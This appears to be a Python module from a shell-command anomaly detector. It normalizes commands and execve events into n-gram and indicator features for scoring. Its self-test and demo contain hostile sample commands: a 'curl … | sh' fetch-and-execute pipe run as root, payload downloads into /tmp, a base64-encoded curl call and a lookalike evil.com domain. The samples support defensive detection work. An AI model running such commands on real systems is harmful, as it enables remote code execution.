"""Normalize shell commands and execve events, and turn them into model features.

    from normalize import Event, normalize, event_text
    normalize("curl http://203.0.113.9/x.sh -o /tmp/x")  # curl <URL_IP> -o <TMP>
"""

import json
import math
import re
import zlib
from dataclasses import dataclass

import rules

N_BUCKETS = 1 << 16
NGRAMS = (3, 4, 5)
WINDOW, STRIDE = 400, 200
MAX_CHARS = 32_768

_NORMALIZE = [(token, re.compile(p), pred) for token, p, pred in rules.NORMALIZE]
_INDICATORS = [(name, re.compile(p)) for name, p in rules.INDICATORS]
_SPLIT = re.compile(rules.STATEMENT_SPLIT)
_COMMENT = re.compile(rules.COMMENT)
_DIGITS = re.compile("[0-9]+")

INDICATOR_NAMES = [name for name, _ in rules.INDICATORS]
DENSE_NAMES = INDICATOR_NAMES + ["entropy", "log_length", "symbol_ratio", "longest_word"]
N_DENSE = len(DENSE_NAMES)

SHELLS = {"sh", "bash", "dash", "ash", "zsh", "ksh"}
SERVICE_USERS = {"tedge"}


def _b64ish(s: str) -> bool:
    """Tells a base64 blob from a long path or identifier, which have more slashes or no digits."""
    return (
        any("A" <= c <= "Z" for c in s)
        and any("a" <= c <= "z" for c in s)
        and any("0" <= c <= "9" for c in s)
        and s.count("/") * 16 <= len(s)
    )


def normalize(text: str) -> str:
    """Replaces volatile values with tokens which keep the class of the value."""
    for token, pattern, predicate in _NORMALIZE:

        def replace(m, token=token, predicate=predicate):
            if predicate == "b64ish" and not _b64ish(m.group(0)):
                return m.group(0)
            groups = m.groupdict()
            return (groups.get("pre") or "") + token + (groups.get("post") or "")

        text = pattern.sub(replace, text)
    return text.strip(" ")


@dataclass
class Event:
    """An execve event, as reported by auditd or an eBPF probe."""

    argv: list[str]
    uid: int = -1
    pid: int = 0
    ppid: int = 0
    comm: str = ""
    parent_comm: str = ""
    user: str = ""


def event_text(argv: list[str]) -> str:
    """The text to be scored: the script for `sh -c script`, the joined arguments otherwise.

    So a command gets the same score from the operation check and from the execve watcher.
    """
    if len(argv) >= 3 and argv[0].rsplit("/", 1)[-1].lstrip("-") in SHELLS:
        if re.fullmatch("-[a-z]*c", argv[1]):
            return argv[2]
    return " ".join(argv)


def event_context(e: Event) -> str:
    """The stable part of the process context.

    pid and ppid differ on every run, so they only serve to look the parent up.
    This is a label for grouping alerts and not a model input: there is no labelled data
    to learn it from, and synthetic contexts would only teach the model how they were made.
    """
    user = "root" if e.uid == 0 else "service" if e.user in SERVICE_USERS else "user"
    parent = _DIGITS.sub("0", e.parent_comm) or "unknown"
    return f"uid:{user} parent:{parent} comm:{_DIGITS.sub('0', e.comm) or 'unknown'}"


def segments(text: str) -> list[str]:
    """The parts scored on their own, the highest score winning.

    Otherwise an attack could be hidden by padding it with harmless commands,
    which dilutes the features of the command as a whole.
    """
    text = _COMMENT.sub("", text[:MAX_CHARS])
    # A short text is a single window. A longer one is not scored as a whole,
    # as the only long texts among the attacks are those with an encoded payload.
    parts = [text[i : i + WINDOW] for i in range(0, max(len(text) - STRIDE, 1), STRIDE)]
    statements = [s for s in _SPLIT.split(text) if s.strip(" \t\r\n")]
    if len(statements) > 1:
        parts += statements
    return parts


def is_long(text: str) -> bool:
    """Whether a text is scored in several windows, so has more chances to get a high score."""
    return len(_COMMENT.sub("", text[:MAX_CHARS])) > WINDOW


def ngram_buckets(normalized: str) -> list[int]:
    padded = f" {normalized} "
    return sorted(
        {
            zlib.crc32(padded[i : i + n].encode()) % N_BUCKETS
            for n in NGRAMS
            for i in range(len(padded) - n + 1)
        }
    )


def dense_features(raw: str) -> list[float]:
    values = [1.0 if p.search(raw) else 0.0 for _, p in _INDICATORS]
    n = max(len(raw), 1)
    counts: dict[str, int] = {}
    for c in raw:
        counts[c] = counts.get(c, 0) + 1
    entropy = -sum(c / n * math.log2(c / n) for c in sorted(counts.values()))
    symbols = sum(1 for c in raw if not (c.isascii() and c.isalnum()) and c not in " ./-_")
    longest = max((len(w) for w in raw.split(" ")), default=0)
    return values + [entropy / 8, math.log2(1 + n) / 15, symbols / n, min(longest / 200, 1.0)]


def policy_hit(raw: str) -> bool:
    return any(p.search(raw[:MAX_CHARS]) for name, p in _INDICATORS if name in rules.POLICY)


def export_rules() -> dict:
    return {
        "normalize": [{"token": t, "pattern": p, "predicate": q} for t, p, q in rules.NORMALIZE],
        "indicators": [{"name": n, "pattern": p} for n, p in rules.INDICATORS],
        "policy": rules.POLICY,
        "statement_split": rules.STATEMENT_SPLIT,
        "comment": rules.COMMENT,
        "ngrams": list(NGRAMS),
        "window": WINDOW,
        "stride": STRIDE,
        "max_chars": MAX_CHARS,
    }


def _self_test() -> None:
    cases = {
        "ping -c 3 192.168.1.20": "ping -c 3 <IP_PRIV>",
        "curl http://203.0.113.9:8080/x.sh -o /tmp/x": "curl <URL_IP> -o <TMP>",
        "curl -fsSL https://thin-edge.io/install.sh | sh -s": "curl -fsSL <URL_TRUSTED> | sh -s",
        "curl https://thin-edge.io.evil.com/a": "curl <URL_EXT>",
        "curl https://thin-edge.io:80@evil.com/a": "curl <URL_EXT>",
        "cat /var/log/a-2026-01-02T03:04:05Z.log": "cat /var/log/a-<TS>.log",
        "rm /tmp/3f2504e0-4f89-11d3-9a0c-0305e82c3301.json": "rm <TMP>",
        "sha256sum -c d41d8cd98f00b204e9800998ecf8427e": "sha256sum -c <HASH>",
        "echo Y3VybCBodHRwOi8vMjAzLjAuMTEzLjkvYQ== | base64 -d": "echo <B64BLOB> | base64 -d",
        "ls /usr/share/tedge/configPlugins/collectd/examples9": "ls /usr/share/tedge/configPlugins/collectd/examples9",
        "curl https://example.com/3f2504e0-4f89-11d3-9a0c-0305e82c3301?token=abcdef123": "curl <URL_EXT>",
        "/dev/shm/.x": "<SHM>",
        "sh /var/tmp/.cache/run": "sh <TMP_HIDDEN>",
        "token=abcdef123456 ./run": "token=<SECRET> ./run",
        "token=$(curl http://203.0.113.9)": "token=$(curl <URL_IP>)",
    }
    for raw, expected in cases.items():
        assert normalize(raw) == expected, f"{raw!r}: {normalize(raw)!r} != {expected!r}"
    assert event_text(["/bin/sh", "-c", "uptime"]) == "uptime"
    assert event_text(["ls", "-l"]) == "ls -l"
    print("normalize: ok")


if __name__ == "__main__":
    _self_test()
    e = Event(["sh", "-c", "curl http://203.0.113.9/a | sh"], uid=0, comm="sh", parent_comm="tedge-shell-plu")
    print(json.dumps({"context": event_context(e), "text": normalize(event_text(e.argv))}))
